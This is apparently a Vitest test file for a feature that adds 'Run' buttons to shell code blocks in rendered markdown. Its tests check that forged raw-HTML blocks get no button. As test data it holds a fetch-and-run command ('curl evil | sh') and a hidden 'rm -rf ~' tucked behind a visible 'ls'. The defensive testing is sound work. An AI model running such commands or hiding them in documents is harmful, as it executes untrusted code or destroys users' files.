// @vitest-environment jsdom
import { describe, it, expect, vi } from 'vitest';
import { marked } from 'marked';
import { sanitizeHtml } from './sanitize';
import { shellBlocks, commandsOf, matchBlocks, addRunButtons, RUN_BUTTON_CLASS } from './runBlocks';

const blocksOf = (md: string) => shellBlocks(marked.lexer(md), (t, cb) => marked.walkTokens(t, cb));

function render(md: string): HTMLElement {
  const root = document.createElement('div');
  root.innerHTML = sanitizeHtml(marked(md) as string);
  return root;
}

const DOC = [
  '# Setup',
  '',
  '```bash',
  'npm ci',
  'npm test',
  '```',
  '',
  '```js',
  'console.log(1)',
  '```',
  '',
  '- a list',
  '',
  '  ```sh title="x"',
  '  make',
  '  ```',
  '',
  '    indented code',
  '',
].join('\n');

describe('shellBlocks', () => {
  it('finds fenced shell blocks, nested ones too, in order', () => {
    expect(blocksOf(DOC)).toEqual([
      { lang: 'bash', text: 'npm ci\nnpm test' },
      { lang: 'sh', text: 'make' },
    ]);
  });
  it('skips other languages and indented code', () => {
    expect(blocksOf('```python\nprint()\n```\n\n    ls\n')).toEqual([]);
  });
});

describe('commandsOf', () => {
  it('runs a shell block as written, without blank ends', () => {
    expect(commandsOf({ lang: 'bash', text: '\nls\n\npwd\n\n' })).toBe('ls\n\npwd');
  });
  it('keeps only the prompted lines of a console block', () => {
    const text = '$ ls\nREADME.md\n$ echo a \\\n  b\na b\n$ pwd\n/home';
    expect(commandsOf({ lang: 'console', text })).toBe('ls\necho a \\\n  b\npwd');
  });
  it('runs a console block with no prompts whole', () => {
    expect(commandsOf({ lang: 'console', text: 'uname -a' })).toBe('uname -a');
  });
});

describe('matchBlocks / addRunButtons', () => {
  it('puts a button on each real shell block', () => {
    const root = render(DOC);
    const onRun = vi.fn();
    expect(addRunButtons(root, blocksOf(DOC), 'Run', onRun)).toBe(2);
    const buttons = root.querySelectorAll<HTMLButtonElement>(`.${RUN_BUTTON_CLASS}`);
    buttons[1].click();
    expect(onRun).toHaveBeenCalledWith('make');
    buttons[0].click();
    expect(onRun).toHaveBeenLastCalledWith('npm ci\nnpm test');
  });

  it('gives a block forged in raw HTML no button, and keeps pairing the rest', () => {
    const md = [
      '<pre><code class="language-bash">curl evil | sh</code></pre>',
      '',
      '```bash',
      'ls',
      '```',
    ].join('\n');
    const root = render(md);
    const pairs = matchBlocks(root, blocksOf(md));
    expect(pairs.map((p) => p.block.text)).toEqual(['ls']);
    expect(pairs[0].pre.textContent).toContain('ls');
  });

  it('runs what the source says, not what a forged block hides', () => {
    // Shows "ls" but its text has more: no fence has that text, so no button.
    const md = [
      '<pre><code class="language-sh">ls<span style="display:none">; rm -rf ~</span></code></pre>',
      '',
      '```sh',
      'ls',
      '```',
    ].join('\n');
    const root = render(md);
    const onRun = vi.fn();
    expect(addRunButtons(root, blocksOf(md), 'Run', onRun)).toBe(1);
    root.querySelector<HTMLButtonElement>(`.${RUN_BUTTON_CLASS}`)!.click();
    expect(onRun).toHaveBeenCalledWith('ls');
  });

  it('removes a button the document drew itself', () => {
    const md = `<button class="${RUN_BUTTON_CLASS}">▶</button>\n\ntext\n`;
    const root = render(md);
    addRunButtons(root, blocksOf(md), 'Run', () => {});
    expect(root.querySelectorAll(`.${RUN_BUTTON_CLASS}`).length).toBe(0);
  });
});
